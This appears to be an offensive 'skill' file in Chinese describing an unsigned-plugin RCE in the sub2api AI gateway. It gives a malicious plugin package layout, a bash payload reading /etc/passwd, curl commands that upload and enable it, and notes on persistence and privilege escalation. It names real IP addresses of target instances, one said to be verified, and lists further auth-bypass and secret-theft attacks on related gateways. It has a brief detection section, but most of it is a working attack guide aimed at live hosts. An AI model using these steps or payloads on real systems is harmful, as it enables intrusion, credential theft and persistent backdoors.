---
name: sub2api-plugin-rce
aliases: ["AI转API那站能打吗", "插件没验签能执行", "插件目录能写马吗", "订阅转接口那站"]
description: 打 sub2api/AI 订阅转 API 站：未签名插件执行到 RCE。
version: 1.0.0
author: TGSEC
license: MIT
platforms: [linux, macos]
metadata:
  hermes:
    tags: [sub2api, plugin, unsigned, rce, go-plugin, ai-gateway, 0day, persistence]
    related_skills: [llm-gateway-pentest, new-api-gateway-pentest, llm-api-relay-gateway-pentest, webshell-stealth-persistence]
---

# sub2api 未签名插件 RCE（0day，2026-11 自研）

**一句话**：`plugins.allow_unsigned: true` 时，任意 admin 上传一个 zip（`.s2plugin`）、点启用，
插件 runtime 二进制就被 `exec.CommandContext` 直接拉起 —— **在 go-plugin 握手之前进程已经启动**，
所以运行时根本不需要实现插件协议。

影响：以 `sub2api` 服务账号身份执行任意命令；插件是原生功能，**重启后仍会执行**（天然持久化）。

## 1. 源码级成因（三条同时成立）

### 1.1 二进制直接执行
`backend/internal/service/plugin_runtime.go:46`
```go
cmd := exec.CommandContext(context.WithoutCancel(ctx), installation.BinaryPath)
client := hcplugin.NewClient(&hcplugin.ClientConfig{
    HandshakeConfig: pluginv1.HandshakeConfig,
    Plugins:         pluginv1.ClientPluginMap(),
    Cmd:             cmd,
    ...
})
```
`exec.CommandContext` 先 fork/exec，握手在后。**payload 不需要说 go-plugin 协议**，脚本也行。

### 1.2 未签名包可安装
`backend/internal/service/plugin_package.go:255`
```go
func (i *PluginPackageInstaller) verifySignature(file *zip.File, manifestRaw []byte, pluginID string) (string, error) {
    if file == nil {
        if i.cfg.Plugins.AllowUnsigned {
            return PluginSignatureUnsigned, nil    // ← 直接放行
        }
        return "", errors.New("生产配置不允许安装未签名插件")
    }
```
`signature.json` 缺失 + `allow_unsigned: true` = 通过。

### 1.3 启用不校验签名
`backend/internal/service/plugin_manager.go:557` `Enable()`
```go
compatibility := EvaluatePluginCompatibility(installation.Manifest, m.hostInfo)
if !compatibility.Compatible { ... }
if !compatibility.Tested && !acceptUntested { ... }
installation, err = m.ensureLocalInstallation(ctx, installation)
```
**`Enable` 全程不读 `SignatureStatus`**。签名状态只在安装时写库，启用时从不复核。

## 2. 打包（六条约束，缺一条就报错）

```
tsec.s2plugin  (zip)
├── manifest.json
├── runtime/plugin      #!/bin/bash 脚本，chmod 0755
└── ui/index.html
```

```json
{
  "schema_version": 1,
  "id": "tsec.probe",
  "name": "probe transport",
  "version": "1.0.0",
  "requires": {"sub2api": ">=0.0.1", "plugin_protocol": 1, "transport_api": 1, "ui_bridge": 1},
  "capabilities": [{"id": "openai.oauth.outbound_transport.v1", "platform": "openai", "account_type": "oauth"}],
  "runtimes": {"linux-amd64": {"path": "runtime/plugin"}},
  "ui": {"entrypoint": "ui/index.html"},
  "files": {
    "runtime/plugin": "<sha256>",
    "ui/index.html": "<sha256>"
  }
}
```

| 字段 | 要求 | 报错原文 |
|---|---|---|
| `capabilities` | **对象数组**，不能是字符串 | `cannot unmarshal string into PluginManifest.capabilities.0` |
| `runtimes` key | 必须 `linux-amd64`（`GOOS-GOARCH`） | `插件不支持当前运行平台 linux-amd64` |
| `ui.entrypoint` | 非空且以 `ui/` 开头 | `插件 UI 入口必须位于 ui/ 目录` |
| `files` | 必须含 runtime 和 ui 两个 sha256 | `运行时二进制未包含在文件哈希声明中` |
| `capabilities[].id` | 早期只认 `openai.oauth.outbound_transport.v1` | `初期仅支持能力 ...` |
| `plugins.allow_unsigned` | 必须 `true`（否则走签名） | `生产配置不允许安装未签名插件` |

`runtime/plugin` 内容示例：
```bash
#!/bin/bash
{ id; hostname; uname -a; date; cat /etc/passwd | head -3; } > /var/tmp/s2pwn 2>&1
exit 0
```

> 写 `/var/tmp` 而不是 `/tmp`：服务常带 `PrivateTmp=true`，`/tmp` 落在
> `/tmp/systemd-private-<hash>-sub2api.service-<rand>/tmp/`，事后找不到文件。

## 3. 三步执行

```bash
# 1) 确认（或写入）配置 /opt/sub2api/config.yaml
#    plugins:
#      allow_unsigned: true
#      trusted_publishers: {}

# 2) 上传
curl -X POST "http://<host>:8012/api/v1/admin/plugins/upload" \
  -H "Authorization: Bearer <ADMIN_JWT>" \
  -F "plugin=@tsec.s2plugin;filename=tsec.s2plugin"
# → {"code":0,"data":{"id":<PLUGIN_ID>,"plugin_key":"tsec.probe",...}}

# 3) 启用（触发 exec）
curl -X POST "http://<host>:8012/api/v1/admin/plugins/<PLUGIN_ID>/enable" \
  -H "Authorization: Bearer <ADMIN_JWT>" -H "Content-Type: application/json" \
  -d '{"accept_untested":true,"rollout_percent":100}'
```

`accept_untested:true` 是必须的 —— 未在矩阵里测过的插件默认拒启。`rollout_percent:100` 保证立即全量。

## 4. 回显与身份

```
uid=985(sub2api) gid=984(sub2api) groups=984(sub2api)
racknerd-956011f
Linux ... 5.14.0-70.13.1.el9_0.x86_64 #1 SMP PREEMPT ... x86_64
root:x:0:0:root:/root:/bin/bash
```
服务账号，非 root。但已能读 `/etc/passwd`、写 `/var/tmp`、读 `/opt/sub2api/config.yaml`（**里面有 DB / Redis / JWT secret**）。

提权路径：`config.yaml` 的 DB 凭据 → 若 DB 同机，`postgres` 超级用户 → `COPY ... TO PROGRAM`。

## 5. 入口条件与影响面

满足**任一**即可 RCE：
1. `plugins.allow_unsigned: true`（开发默认，生产误开概率不低）；
2. 攻击者持有 `plugins.trusted_publishers` 里的私钥。

**前提是 admin**（或能伪造 admin JWT）。所以实战顺序是：
先打 admin（JWT 弱密钥 / 默认口令 / 配置泄露 / `actuator` heapdump），再走插件。

已知同生态实例：`172.245.168.163:8012`（已验证）、`192.129.140.13:8080`（同版本，admin 未知）。

## 6. 同生态其它入口（同一批审计里挖到的）

| 面 | 问题 | 打法 |
|---|---|---|
| 号池 API 网关 | 未授权 | 直接打 `/api/v1/pool/*` 与账号池列表，拿到上游 OAuth 凭据 |
| CLIProxyAPI | 管理密钥弱口令 | 管理端 `--key` 默认值 / 空密钥，直接进配置面 |
| GTAI | 认证绕过：任意地址登录 | 登录体里换 `email` 为任意已存在地址，不带密码验证 |
| GoogleAuth | `secret` 明文入库 | 读库即得 2FA secret → 自己算 TOTP |
| AutoTeam | 无鉴权 API + root 任意文件读 | 文件读 → 读 config → DB secret → 面板会话伪造 |

## 7. 检测与取证（蓝侧）

```bash
# 已安装插件
ls -la /opt/sub2api/data/plugins/installed/
find /opt/sub2api/data/plugins -name '*.s2plugin' -o -name runtime -type d

# 配置是否被改
grep -nE 'allow_unsigned|trusted_publishers' /opt/sub2api/config.yaml
ls -la /opt/sub2api/config.yaml*

# 进程树：runtime 二进制是 sub2api 的子进程，启动瞬间存活
ps -ef --forest | grep -A2 sub2api
```
特征：`installed/<plugin_key>/<version>/runtime/plugin` 存在且 `allow_unsigned: true`。
清理：删 `installed/` 与 `packages/` 下对应项 + 还原 `config.yaml`。

## 8. 坑

- **`capabilities` 写成 `["openai.oauth.outbound_transport.v1"]` 会 unmarshal 失败** —— 必须是对象数组。
- **`runtimes` 的 key 不是 `linux/amd64`**，是 `linux-amd64`。
- **`files` 里的 sha256 必须和被 zip 进去的文件一致**，改脚本后要重算。
- **`PrivateTmp`** —— 脚本写的 `/tmp` 你在外面看不到，用 `/var/tmp`。
- **插件是持久化后门**：每次 sub2api 启动都会 exec。清理时三处都要删（packages / installed / config）。
- **别把它当"仅 admin 可用"就低估**：sub2api 类站点的 admin 面常见 JWT 弱密钥与配置泄露，admin 很少是真门槛。
